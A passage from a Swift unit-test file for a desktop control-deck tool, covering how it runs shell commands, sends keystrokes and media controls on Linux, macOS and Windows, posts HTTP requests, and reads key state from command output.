        XCTAssertTrue(WindowsCommandLine.isCommandInterpreter(c.executable), c.executable)
        XCTAssertEqual(c.arguments, ["/d", "/s", "/c", "make all"])
        #else
        XCTAssertEqual(c.executable, "/bin/sh")
        XCTAssertEqual(c.arguments, ["-c", "make all"])
        #endif
        XCTAssertEqual(c.directory, "/src")
        XCTAssertEqual(c.environment["GLANCE_KEY"], "Build")
        XCTAssertEqual(runner.timeouts, [90])
        _ = await run(#"{"run": "true"}"#, runner: runner)
        XCTAssertEqual(runner.timeouts.last, 30, "default timeout")
    }

    func testFailuresSayWhy() async {
        let exit2 = FakeRunner { _ in HostResult(status: 2, output: "", error: "make: *** No rule to make target 'x'.\n") }
        let r1 = await run(#"{"run": "make x"}"#, runner: exit2)
        XCTAssertEqual(r1, .failed("exit 2: make: *** No rule to make target 'x'."))
        let slow = FakeRunner { _ in HostResult(status: nil, timedOut: true) }
        let r2 = await run(#"{"run": "sleep 100"}"#, runner: slow)
        XCTAssertEqual(r2, .failed("timed out"))
        let missing = FakeRunner { _ in HostResult(status: 127, error: "sh: nope: not found") }
        let r3 = await run(#"{"run": "nope"}"#, runner: missing)
        XCTAssertEqual(r3, .failed("command not found"))
        let notInstalled = FakeRunner { _ in HostResult(status: nil, launchError: "not installed: wtype") }
        let r4 = await run(#"{"keys": "ctrl+c"}"#, runner: notInstalled)
        XCTAssertEqual(r4, .failed("not installed: wtype"))
    }

    func testPlatformActions() async {
        let runner = FakeRunner()
        _ = await run(#"{"open": "https://example.com"}"#, runner: runner)
        _ = await run(#"{"app": "terminal"}"#, runner: runner)
        _ = await run(#"{"keys": "ctrl+shift+m"}"#, runner: runner)
        _ = await run(#"{"text": "hello"}"#, runner: runner)
        _ = await run(#"{"media": "mic-mute"}"#, runner: runner)
        let c = runner.commands
        XCTAssertEqual(c[0], HostCommand("xdg-open", ["https://example.com"], detached: true))
        XCTAssertEqual(c[1], HostCommand("foot", detached: true))
        XCTAssertEqual(c[2], HostCommand("wtype", ["-M", "ctrl", "-M", "shift", "-k", "m", "-m", "shift", "-m", "ctrl"]))
        XCTAssertEqual(c[3], HostCommand("wtype", ["--", "hello"]))
        XCTAssertEqual(c[4], HostCommand("wpctl", ["set-mute", "@DEFAULT_AUDIO_SOURCE@", "toggle"]))
    }

    func testTransportGoesToThePlayerWhenThereIsOne() async throws {
        let source = FakeSource([NowPlayingInfo(playerID: "org.mpris.MediaPlayer2.mpv", playerName: "mpv", state: .playing, title: "T")])
        let monitor = NowPlayingMonitor(source: source, runner: FakeRunner())
        _ = monitor.snapshot()
        for _ in 0..<50 where monitor.snapshot().current == nil { try await Task.sleep(nanoseconds: 20_000_000) }
        XCTAssertNotNil(monitor.snapshot().current)
        let runner = FakeRunner()
        let r5 = await run(#"{"media": "next"}"#, runner: runner, nowPlaying: monitor)
        XCTAssertEqual(r5, .done(nil))
        XCTAssertEqual(source.sent, [.next])
        XCTAssertTrue(runner.commands.isEmpty)
        // No player: the desktop's media key.
        _ = await run(#"{"media": "next"}"#, runner: runner)
        XCTAssertEqual(runner.commands, [HostCommand("wtype", ["-k", "XF86AudioNext"])])
    }

    func testHTTP() async {
        let http = FakeHTTP { r -> (status: Int?, body: String, error: String?) in
            if r.url.hasSuffix("/bad") { return (500, "", nil) }
            if r.url.hasSuffix("/down") { return (nil, "", "cannot reach h") }
            return (204, "", nil)
        }
        let r6 = await run(#"{"http": "http://h/ok", "body": {"a": 1}}"#, http: http)
        XCTAssertEqual(r6, .done(nil))
        XCTAssertEqual(http.sent.first?.method, "POST")
        XCTAssertEqual(http.sent.first?.body, #"{"a":1}"#)
        let r7 = await run(#"{"http": "http://h/bad"}"#, http: http)
        XCTAssertEqual(r7, .failed("HTTP 500"))
        let r8 = await run(#"{"http": "http://h/down"}"#, http: http)
        XCTAssertEqual(r8, .failed("cannot reach h"))
    }

    func testPageLaunchAndSteps() async {
        let shown = Locked<[String]>([])
        let showPage: @Sendable (String, String?) -> Bool = { page, board in
            shown.mutate { $0.append("\(page)@\(board ?? "-")") }
            return page != "nope"
        }
        let r9 = await run(#"{"page": "playing"}"#, showPage: showPage)
        XCTAssertEqual(r9, .done(nil))
        let r10 = await run(#"{"page": "clock", "board": "left"}"#, showPage: showPage)
        XCTAssertEqual(r10, .done(nil))
        let r11 = await run(#"{"page": "nope", "board": "left"}"#, showPage: showPage)
        XCTAssertEqual(r11, .failed("no page nope on left"))
        XCTAssertEqual(shown.value, ["playing@-", "clock@left", "nope@left"])
        let r12 = await run(#"{"page": "x"}"#)
        XCTAssertEqual(r12, .failed("no pages here"))

        let r13 = await run(#"{"launch": "fix-ci"}"#, launch: { "launched \($0)" })
        XCTAssertEqual(r13, .done("launched fix-ci"))
        let r14 = await run(#"{"launch": "x"}"#, launch: { _ in throw DeskError("no preset called x") })
        XCTAssertEqual(r14, .failed("no preset called x"))

        let runner = FakeRunner { c in c.arguments.last == "false" ? HostResult(status: 1) : HostResult(status: 0, output: "ok \(c.arguments.last!)") }
        let r15 = await run(#"{"steps": [{"run": "a"}, {"run": "b"}]}"#, runner: runner)
        XCTAssertEqual(r15, .done("ok b"))
        let r16 = await run(#"{"steps": [{"run": "a"}, {"run": "false"}, {"run": "c"}]}"#, runner: runner)
        XCTAssertEqual(r16, .failed("step 2: exit 1"))
        XCTAssertFalse(runner.commands.contains { $0.arguments.last == "c" }, "stops at the first failure")
    }

    func testPerformShowsRunningThenResultAndRepollsState() async throws {
        let runner = FakeRunner { c in HostResult(status: 0, output: c.arguments.last == "probe" ? "on" : "") }
        let runtime = DeckRuntime(services: services(runner: runner))
        let toggle = key(#"{"label": "Fan", "run": "toggle", "state": {"run": "probe", "on": "on", "interval": 600}}"#)
        runtime.poll([("fan", toggle)], allowed: { _ in true })
        await runtime.settle()
        XCTAssertEqual(runtime.status("fan").reading, KeyReading(lit: true))
        runtime.poll([("fan", toggle)], allowed: { _ in true })
        await runtime.settle()
        XCTAssertEqual(runner.commands.count, 1, "not due again for 600 s")

        runtime.perform(toggle.action!, key: toggle, id: "fan")
        XCTAssertTrue(runtime.status("fan").isRunning || runner.commands.count == 2)
        await runtime.settle()
        guard case .done = runtime.status("fan").phase else { return XCTFail("\(runtime.status("fan").phase)") }
        XCTAssertTrue(runtime.isAnimating, "the result shows for a moment")
        runtime.poll([("fan", toggle)], allowed: { _ in true })
        await runtime.settle()
        XCTAssertEqual(runner.commands.map { $0.arguments.last }, ["probe", "toggle", "probe"], "a press polls again at once")

        let blocked = DeckRuntime(services: services(runner: runner))
        blocked.poll([("fan", toggle)], allowed: { _ in false })
        await blocked.settle()
        XCTAssertEqual(runner.commands.count, 3, "an unapproved key's state command does not run")
    }

    func testStateTimeoutAndProbes() async {
        let runner = FakeRunner { c in
            if c.executable == "wpctl" { return HostResult(status: 0, output: "Volume: 0.45 [MUTED]\n") }
            return HostResult(status: nil, timedOut: true)
        }
        let runtime = DeckRuntime(services: services(runner: runner))
        let slow = key(#"{"run": "x", "state": {"run": "sleep 9", "timeout": 1}}"#)
        let r1 = await runtime.readState(slow.state!, key: slow)
        XCTAssertEqual(r1, KeyReading(lit: false, error: "timed out"))
        XCTAssertEqual(runner.timeouts, [1])
        let muted = key(#"{"media": "mute", "state": {"probe": "muted", "show": true}}"#)
        let r2 = await runtime.readState(muted.state!, key: muted)
        XCTAssertEqual(r2, KeyReading(lit: true, value: "MUTED"))
    }
}

// MARK: State readings

final class DeckStateReaderTests: XCTestCase {
    func spec(on: String? = nil, field: String? = nil, show: Bool = false) -> DeckStateSpec {
        DeckStateSpec(source: .run("x", cwd: nil), on: on, field: field, show: show)
    }

    func testExitStatusRegexAndShow() {
        XCTAssertEqual(DeckStateReader.read(spec(), output: "", succeeded: true), KeyReading(lit: true))
        XCTAssertEqual(DeckStateReader.read(spec(), output: "", succeeded: false), KeyReading(lit: false))
        XCTAssertEqual(DeckStateReader.read(spec(on: "^ON$"), output: "on\n", succeeded: true), KeyReading(lit: true), "case-insensitive")
        XCTAssertEqual(DeckStateReader.read(spec(on: "active"), output: "inactive", succeeded: true).lit, true, "a search, not a full match")
        XCTAssertEqual(DeckStateReader.read(spec(on: "^active"), output: "inactive", succeeded: true).lit, false)
        XCTAssertEqual(DeckStateReader.read(spec(on: "x"), output: "x", succeeded: false).lit, false, "a failed command is never lit")
        XCTAssertEqual(DeckStateReader.read(spec(show: true), output: "  3 PRs  \nmore\n", succeeded: true), KeyReading(lit: true, value: "3 PRs"))
    }

    func testJSONField() {
        let ha = #"{"state": "on", "attributes": {"brightness": 128, "list": [{"n": "a"}]}}"#
        XCTAssertEqual(DeckStateReader.read(spec(on: "^on$", field: "state"), output: ha, succeeded: true), KeyReading(lit: true))
        XCTAssertEqual(DeckStateReader.read(spec(field: "attributes.brightness", show: true), output: ha, succeeded: true).value, "128")
        XCTAssertEqual(DeckStateReader.read(spec(field: "attributes.list.0.n", show: true), output: ha, succeeded: true).value, "a")
        XCTAssertEqual(DeckStateReader.read(spec(field: "nope"), output: ha, succeeded: true), KeyReading(lit: false, error: "no nope in reply"))
    }

    func testAScriptCanDriveTheWholeKey() {
        let out = #"{"lit": true, "value": "PASS", "label": "CI", "icon": "test", "tone": "green"}"#
        XCTAssertEqual(DeckStateReader.read(spec(), output: out, succeeded: true), KeyReading(lit: true, value: "PASS", label: "CI", icon: "test", tone: .ok))
        XCTAssertEqual(DeckStateReader.read(spec(), output: #"{"value": 3}"#, succeeded: true), KeyReading(lit: false, value: "3"))
        XCTAssertEqual(DeckStateReader.read(spec(), output: #"{"other": 1}"#, succeeded: true), KeyReading(lit: true), "other JSON is plain output")
    }
}

// MARK: Real processes

final class HostProcessTests: XCTestCase {
    #if os(Windows)
    // The same checks through cmd.exe, which `.shell` means on Windows.
    static let system32 = (ProcessInfo.processInfo.environment["SystemRoot"] ?? "C:\\Windows") + "\\System32\\"

    func testExitStatusOutputAndErrors() async {
        let p = HostProcess()
        let ok = await p.run(.shell("echo hi& echo oops>&2"), timeout: 5)
        XCTAssertEqual(ok.status, 0)
        XCTAssertEqual(ok.output, "hi\r\n")
        XCTAssertEqual(ok.error, "oops\r\n")
        let bad = await p.run(.shell("echo nope>&2& exit 3"), timeout: 5)
        XCTAssertEqual(bad.failureReason, "exit 3: nope")
        let env = await p.run(.shell("echo %GLANCE_KEY%", environment: ["GLANCE_KEY": "Build"]), timeout: 5)
        XCTAssertEqual(env.output, "Build\r\n")
        let dir = await p.run(.shell("cd", directory: "C:\\"), timeout: 5)
        XCTAssertEqual(dir.output, "C:\\\r\n")
        let missing = await p.run(HostCommand("glance-no-such-program-xyz"), timeout: 5)
        XCTAssertFalse(missing.succeeded)
        XCTAssertNotNil(missing.launchError)
    }

    func testTimeoutKillsTheWholeGroup() async {
        let start = Date()
        let r = await HostProcess().run(.shell("start /b ping -n 30 127.0.0.1 >nul& ping -n 30 127.0.0.1 >nul& echo never"), timeout: 0.5)
        XCTAssertTrue(r.timedOut)
        XCTAssertEqual(r.failureReason, "timed out")
        XCTAssertLessThan(Date().timeIntervalSince(start), 5)
    }

    func testStdinAndDetached() async {
        let r = await HostProcess().run(HostCommand(Self.system32 + "sort.exe", input: "piped"), timeout: 5)
        XCTAssertEqual(r.output, "piped\r\n")
        let start = Date()
        let d = await HostProcess().run(HostCommand(Self.system32 + "ping.exe", ["-n", "6", "127.0.0.1"], detached: true), timeout: 5)
        XCTAssertTrue(d.succeeded, "a detached program that is still running after the grace period counts as started")
        XCTAssertLessThan(Date().timeIntervalSince(start), 2)
        var quick = HostCommand.shell("exit 4")
        quick.detached = true
        let q = await HostProcess().run(quick, timeout: 5)
        XCTAssertEqual(q.status, 4, "one that dies at once reports why")
    }
    #else
    func testExitStatusOutputAndErrors() async {
        let p = HostProcess()
        let ok = await p.run(.shell("echo hi; echo oops >&2"), timeout: 5)
        XCTAssertEqual(ok.status, 0)
        XCTAssertEqual(ok.output, "hi\n")
        XCTAssertEqual(ok.error, "oops\n")
        let bad = await p.run(.shell("echo nope >&2; exit 3"), timeout: 5)
        XCTAssertEqual(bad.failureReason, "exit 3: nope")
        let env = await p.run(.shell("printf %s \"$GLANCE_KEY\"", environment: ["GLANCE_KEY": "Build"]), timeout: 5)
        XCTAssertEqual(env.output, "Build")
        let dir = await p.run(.shell("pwd", directory: "/"), timeout: 5)
        XCTAssertEqual(dir.output, "/\n")
        let missing = await p.run(HostCommand("glance-no-such-program-xyz"), timeout: 5)
        XCTAssertFalse(missing.succeeded)
        XCTAssertNotNil(missing.launchError)
    }

    func testTimeoutKillsTheWholeGroup() async {
        let start = Date()
        let r = await HostProcess().run(.shell("sleep 30 & sleep 30; echo never"), timeout: 0.5)
        XCTAssertTrue(r.timedOut)
        XCTAssertEqual(r.failureReason, "timed out")
        XCTAssertLessThan(Date().timeIntervalSince(start), 5)
    }

    func testStdinAndDetached() async {
        let r = await HostProcess().run(HostCommand("/bin/cat", input: "piped"), timeout: 5)
        XCTAssertEqual(r.output, "piped")
        let start = Date()
        let d = await HostProcess().run(HostCommand("/bin/sleep", ["5"], detached: true), timeout: 5)
        XCTAssertTrue(d.succeeded, "a detached program that is still running after the grace period counts as started")
        XCTAssertLessThan(Date().timeIntervalSince(start), 2)
        let quick = await HostProcess().run(HostCommand("/bin/sh", ["-c", "exit 4"], detached: true), timeout: 5)
        XCTAssertEqual(quick.status, 4, "one that dies at once reports why")
    }
    #endif
}

// MARK: Platforms

final class DeskPlatformTests: XCTestCase {
    func testLinuxFallsBackSensibly() {
        let x11 = LinuxDeskPlatform(environment: ["DISPLAY": ":0"], installed: ["xdotool", "pactl", "gio"])
        XCTAssertEqual(try x11.keystroke(KeyChord("super+l")!).get(), HostCommand("xdotool", ["key", "--clearmodifiers", "super+l"]))
        XCTAssertEqual(try x11.type("hi").get(), HostCommand("xdotool", ["type", "--clearmodifiers", "--", "hi"]))
        XCTAssertEqual(try x11.media(.volumeUp).get(), HostCommand("pactl", ["set-sink-volume", "@DEFAULT_SINK@", "+5%"]))
        XCTAssertEqual(try x11.open("/tmp").get(), HostCommand("gio", ["open", "/tmp"], detached: true))
        let bare = LinuxDeskPlatform(environment: ["WAYLAND_DISPLAY": "w"], installed: [])
        XCTAssertEqual(bare.keystroke(KeyChord("a")!), .failure(DeskError("needs wtype")))
        XCTAssertEqual(bare.media(.mute), .failure(DeskError("needs wpctl or pactl")))
        XCTAssertEqual(bare.app("terminal"), .failure(DeskError("no terminal found")))
        XCTAssertNil(bare.probeCommand(.muted))
    }

    func testLinuxProbes() {
        let p = linux
        XCTAssertEqual(p.probeCommand(.micMuted), HostCommand("wpctl", ["get-volume", "@DEFAULT_AUDIO_SOURCE@"]))
        XCTAssertEqual(p.readProbe(.muted, HostResult(status: 0, output: "Volume: 0.45\n")), ProbeReading(lit: false, value: "45%"))
        XCTAssertEqual(p.readProbe(.muted, HostResult(status: 0, output: "Volume: 0.45 [MUTED]\n")), ProbeReading(lit: true, value: "MUTED"))
        XCTAssertEqual(p.readProbe(.volume, HostResult(status: 0, output: "Volume: 1.00\n")), ProbeReading(lit: true, value: "100%"))
        XCTAssertEqual(p.readProbe(.micMuted, HostResult(status: 0, output: "Mute: yes\n")), ProbeReading(lit: true, value: "MUTED"))
        XCTAssertNil(p.readProbe(.muted, HostResult(status: 1)))
    }

    func testMacCommands() {
        let mac = MacDeskPlatform()
        XCTAssertEqual(try mac.open("https://x").get(), HostCommand("/usr/bin/open", ["https://x"]))
        XCTAssertEqual(try mac.app("Spotify").get(), HostCommand("/usr/bin/open", ["-a", "Spotify"]))
        XCTAssertEqual(
            try mac.keystroke(KeyChord("cmd+shift+4")!).get().arguments,
            ["-e", "on run argv", "-e", "tell application \"System Events\" to keystroke (item 1 of argv) using {command down, shift down}", "-e", "end run", "--", "4"])
        XCTAssertEqual(
            try mac.keystroke(KeyChord("ctrl+cmd+q")!).get().arguments.last?.contains("keystroke (item 1 of argv) using {control down, command down}"), false)
        XCTAssertTrue(try mac.keystroke(KeyChord("cmd+enter")!).get().arguments[1].contains("key code 36 using {command down}"))
        XCTAssertEqual(try mac.type("say \"hi\"").get().arguments.last, "say \"hi\"", "text goes in argv, never into the script")
        XCTAssertEqual(mac.media(.next), .failure(DeskError("no player to send next to")))
        let settings = HostResult(status: 0, output: "output volume:50, input volume:0, alert volume:100, output muted:true\n")
        XCTAssertEqual(mac.readProbe(.muted, settings), ProbeReading(lit: true, value: "MUTED"))
        XCTAssertEqual(mac.readProbe(.micMuted, settings), ProbeReading(lit: true, value: "MUTED"))
        XCTAssertEqual(mac.readProbe(.volume, HostResult(status: 0, output: "output volume:31, input volume:75, alert volume:100, output muted:false")), ProbeReading(lit: true, value: "31%"))
    }
}

/// A tiny lock-protected box for test closures.
final class Locked<T>: @unchecked Sendable {
    private let lock = NSLock()
    private var _value: T
    init(_ value: T) { _value = value }
    var value: T { lock.lock(); defer { lock.unlock() }; return _value }
    func mutate(_ body: (inout T) -> Void) { lock.lock(); body(&_value); lock.unlock() }
}

final class DeckDocsTests: XCTestCase {
    /// `docs/deck/deck-<platform>.json` are copies of the built-in decks for
    /// people (and agents) to start from. Set GLANCE_WRITE_DECK_DOCS=1 to
    /// rewrite them.
    func testDocsCopiesMatchTheBuiltInDecks() throws {
        let docs = URL(fileURLWithPath: #filePath).deletingLastPathComponent().appendingPathComponent("../../../docs/deck").standardized
        for platform in ["linux", "macos", "windows"] {
            let file = docs.appendingPathComponent("deck-\(platform).json")
            let json = DeckDefaults.json(for: platform) + "\n"
            if ProcessInfo.processInfo.environment["GLANCE_WRITE_DECK_DOCS"] == "1" {
                try json.write(to: file, atomically: true, encoding: .utf8)
            }
            XCTAssertEqual(try String(contentsOf: file, encoding: .utf8), json, "run the tests with GLANCE_WRITE_DECK_DOCS=1")
        }
    }
}
